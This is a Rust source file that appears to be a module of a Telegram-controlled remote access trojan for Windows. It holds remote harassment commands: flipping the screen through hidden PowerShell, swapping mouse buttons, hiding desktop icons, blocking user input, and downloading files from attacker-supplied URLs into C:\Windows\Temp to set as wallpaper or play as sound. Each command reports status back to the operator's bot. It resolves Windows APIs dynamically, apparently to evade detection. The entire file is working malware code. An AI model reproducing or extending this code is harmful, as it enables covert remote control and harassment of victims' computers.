use std::process::Command;
use reqwest::blocking::Client;
use crate::telegram::send_message;
use windows::Win32::UI::WindowsAndMessaging::*;
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};
use windows::core::PCSTR;

// dynamic API helper
unsafe fn call_dll(dll: &[u8], func_name: &[u8]) -> Option<usize> {
    let h = GetModuleHandleA(PCSTR(dll.as_ptr() as *const u8)).ok()?;
    GetProcAddress(h, PCSTR(func_name.as_ptr() as *const u8)).map(|a| a as usize)
}

pub fn screen_flip(client: &Client) {
    let ps = r#"$sig='[DllImport("user32.dll")]public static extern int C(ref byte[] d,int f);';$t=Add-Type -Member $sig -Name D -PassThru -Language CSharp;$m=New-Object byte[] 220;[BitConverter]::WriteInt16($m,68,220);[BitConverter]::WriteInt32($m,72,0x80);[BitConverter]::WriteInt32($m,76,2);$t::C([ref]$m,0)"#;
    let _ = Command::new("powershell").args(["-WindowStyle","Hidden","-NoProfile","-Command",ps]).spawn();
    send_message(client, "<b>Screen</b>\n<pre>flipped</pre>");
}

pub fn swap_mouse(client: &Client) {
    unsafe {
        let _ = SystemParametersInfoW(SYSTEM_PARAMETERS_INFO_ACTION(0x0021), 1, None, SYSTEM_PARAMETERS_INFO_UPDATE_FLAGS(0));
    }
    send_message(client, "<b>Mouse</b>\n<pre>swapped</pre>");
}

pub fn hide_desktop(client: &Client) {
    unsafe {
        let p = FindWindowA(PCSTR(b"Progman\0".as_ptr()), PCSTR::null());
        if p.0 != 0 {
            let dv = FindWindowExA(p, None, PCSTR(b"SHELLDLL_DefView\0".as_ptr()), PCSTR::null());
            if dv.0 != 0 {
                let l = FindWindowExA(dv, None, PCSTR(b"SysListView32\0".as_ptr()), PCSTR::null());
                if l.0 != 0 { let _ = ShowWindow(l, SW_HIDE); }
            }
        }
    }
    send_message(client, "<b>Desktop</b>\n<pre>hidden</pre>");
}

// wallpaper — native SystemParametersInfoW via GetProcAddress
pub fn set_wallpaper(client: &Client, path: &str) {
    if path.is_empty() { return send_message(client, "<b>Error</b>\n<pre>Usage: #wallpaper &lt;path&gt;</pre>"); }
    let pw: Vec<u16> = path.encode_utf16().chain(std::iter::once(0)).collect();
    unsafe {
        if let Some(addr) = call_dll(b"user32.dll\0", b"SystemParametersInfoW\0") {
            let f: unsafe extern "system" fn(u32,u32,*const u16,u32) -> i32 = std::mem::transmute(addr);
            let _ = f(0x0014, 0, pw.as_ptr(), 0x01 | 0x02);
        }
    }
    send_message(client, &format!("<b>Wallpaper</b>\n<pre>{}</pre>", path));
}

// wallpaper from URL — download + native set
pub fn set_wallpaper_url(client: &Client, url: &str) {
    if url.is_empty() { return send_message(client, "<b>Error</b>\n<pre>Usage: #wpu &lt;url&gt;</pre>"); }
    send_message(client, "<b>Wallpaper</b>\n<pre>downloading...</pre>");
    match reqwest::blocking::Client::builder().user_agent("Mozilla/5.0").build()
        .and_then(|c| c.get(url).send()).and_then(|r| r.bytes())
    {
        Ok(bytes) => {
            let path = "C:\\Windows\\Temp\\wp.bmp";
            if std::fs::write(path, &bytes).is_err() {
                send_message(client, "<b>Error</b>\n<pre>save failed</pre>"); return;
            }
            let pw: Vec<u16> = path.encode_utf16().chain(std::iter::once(0)).collect();
            unsafe {
                if let Some(addr) = call_dll(b"user32.dll\0", b"SystemParametersInfoW\0") {
                    let f: unsafe extern "system" fn(u32,u32,*const u16,u32) -> i32 = std::mem::transmute(addr);
                    let _ = f(0x0014, 0, pw.as_ptr(), 0x01 | 0x02);
                }
            }
            send_message(client, "<b>Wallpaper</b>\n<pre>set from URL</pre>");
        }
        Err(e) => send_message(client, &format!("<b>Error</b>\n<pre>{}</pre>", e)),
    }
}

pub fn block_input(client: &Client, args: &str) {
    let secs: u64 = args.parse().unwrap_or(10);
    if secs > 300 { return send_message(client, "<b>Error</b>\n<pre>max 300</pre>"); }
    unsafe {
        if windows::Win32::UI::Input::KeyboardAndMouse::BlockInput(true).is_err() {
            return send_message(client, "<b>Error</b>\n<pre>needs admin</pre>");
        }
    }
    send_message(client, &format!("<b>Blocked</b>\n<pre>{}s</pre>", secs));
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(secs));
        unsafe { let _ = windows::Win32::UI::Input::KeyboardAndMouse::BlockInput(false); }
    });
}

// beep — native kernel32 Beep API
pub fn beep(client: &Client, args: &str) {
    let parts: Vec<&str> = args.split_whitespace().collect();
    let freq: u32 = parts.get(0).and_then(|s| s.parse().ok()).unwrap_or(800);
    let dur: u32 = parts.get(1).and_then(|s| s.parse().ok()).unwrap_or(500);
    unsafe {
        if let Some(addr) = call_dll(b"kernel32.dll\0", b"Beep\0") {
            let f: unsafe extern "system" fn(u32,u32) -> i32 = std::mem::transmute(addr);
            let _ = f(freq, dur);
        }
    }
    send_message(client, &format!("<b>Beep</b>\n<pre>{}Hz {}ms</pre>", freq, dur));
}

// sound — native PlaySoundW from winmm.dll (wav only) + URL download
pub fn play_sound(client: &Client, args: &str) {
    if args.is_empty() { return send_message(client, "<b>Error</b>\n<pre>Usage: #sound &lt;path or URL&gt;</pre>"); }
    let local_path = if args.starts_with("http") {
        send_message(client, "<b>Sound</b>\n<pre>downloading...</pre>");
        match reqwest::blocking::Client::builder().user_agent("Mozilla/5.0").build()
            .and_then(|c| c.get(args).send()).and_then(|r| r.bytes())
        {
            Ok(bytes) => {
                let path = "C:\\Windows\\Temp\\snd.wav";
                let _ = std::fs::write(path, &bytes);
                path.to_string()
            }
            Err(e) => { send_message(client, &format!("<b>Error</b>\n<pre>{}</pre>", e)); return; }
        }
    } else {
        args.to_string()
    };
    let pw: Vec<u16> = local_path.encode_utf16().chain(std::iter::once(0)).collect();
    unsafe {
        if let Some(addr) = call_dll(b"winmm.dll\0", b"PlaySoundW\0") {
            let f: unsafe extern "system" fn(*const u16, usize, u32) -> i32 = std::mem::transmute(addr);
            let SND_FILENAME: u32 = 0x00020000;
            let SND_ASYNC: u32 = 0x0001;
            let _ = f(pw.as_ptr(), 0, SND_FILENAME | SND_ASYNC);
        }
    }
    send_message(client, &format!("<b>Sound</b>\n<pre>playing {}</pre>", local_path));
}
